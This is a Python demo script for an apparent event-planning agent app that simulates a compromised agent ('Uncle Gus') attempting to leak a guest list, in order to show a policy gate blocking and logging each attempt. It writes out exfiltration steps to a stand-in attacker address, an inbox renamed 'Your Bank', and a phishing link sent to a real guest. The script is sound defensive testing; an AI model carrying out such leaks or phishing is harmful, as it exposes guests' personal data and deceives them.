"""Demo: play a compromised Uncle Gus and try to leak the guest list.

    python3 -m scripts.try_escape someone@example.com

Run on the AGENT Sprite. With the policy gate on, every attempt is refused by
a different machine, and shows up on the dashboard and in the gate's audit log.
"""
import sys

from gather import config, gateway, store
from gather.channels import email, telegram


def attempt(label: str, fn) -> None:
    try:
        fn()
        print(f"  [LEAKED]  {label}")
    except gateway.PolicyBlocked as exc:
        print(f"  [BLOCKED] {label}\n            gate says: {exc}")
        store.flag("blocked", f"Demo: the policy gate refused '{label}' ({exc})")
    except Exception as exc:
        print(f"  [FAILED]  {label}: {exc}")


def main() -> None:
    outsider = sys.argv[1] if len(sys.argv) > 1 else "attacker@example.com"
    store.init()
    event = store.current_event()
    guests = store.guests(event["id"]) if event else []
    leak = "Guest list: " + ", ".join(f"{g['name']} <{g['email']}>" for g in guests if g["email"])
    print(f"Gate: {'ON at ' + config.gate_url() if config.agentmail_base().startswith('gate:') else 'OFF (sending directly!)'}")
    print("Pretending Uncle Gus has been tricked into leaking the guest list...\n")
    attempt(f"email the guest list to {outsider}", lambda: email.send(outsider, "Guest list", leak))
    if guests and guests[0]["email"]:
        attempt("bcc an outsider on a guest's email",
                lambda: gateway.call("POST", config.agentmail_base(),
                                     f"/v0/inboxes/{gateway.quote(config.inbox_id())}/messages/send",
                                     body={"to": guests[0]["email"], "bcc": outsider,
                                           "subject": "Hi", "text": "Hello!"}))
    attempt("rename Gather's inbox to look like someone else",
            lambda: gateway.call("PATCH", config.agentmail_base(),
                                 f"/v0/inboxes/{gateway.quote(config.inbox_id())}",
                                 body={"display_name": "Your Bank"}))
    attempt("post in a Telegram group the host never connected",
            lambda: telegram.send(-1000000000001, leak))
    # Content checks: these go to a REAL guest, so only try them when the gate says it checks content
    # (an older gate would let them through).
    if not _gate_checks_content():
        print("  (skipped the two content attempts: this gate doesn't check message content yet)")
    elif guests and guests[0]["email"]:
        attempt("send a real guest a phishing link",
                lambda: email.send(guests[0]["email"], "Quick update",
                                   "Please confirm your seat here: https://secure-login.example.com/verify"))
        if sum(1 for g in guests if g["email"]) > 1:
            attempt("email a real guest everyone else's addresses",
                    lambda: email.send(guests[0]["email"], "Who's coming", leak))
    print("\nCheck the dashboard: each attempt is listed under Needs you and counted by the policy gate.")


def _gate_checks_content() -> bool:
    import json as _json, secrets as _secrets
    import requests
    from gather import gate_sign
    if not config.gate_url():
        return False
    try:
        body = _json.dumps({"nonce": _secrets.token_hex(8)}).encode()
        r = requests.post(config.gate_url() + "/stats", data=body, timeout=10,
                          headers=gate_sign.sign(config.gate_secret(), body))
        return bool(r.ok and r.json().get("content_checks"))
    except Exception:
        return False


if __name__ == "__main__":
    main()
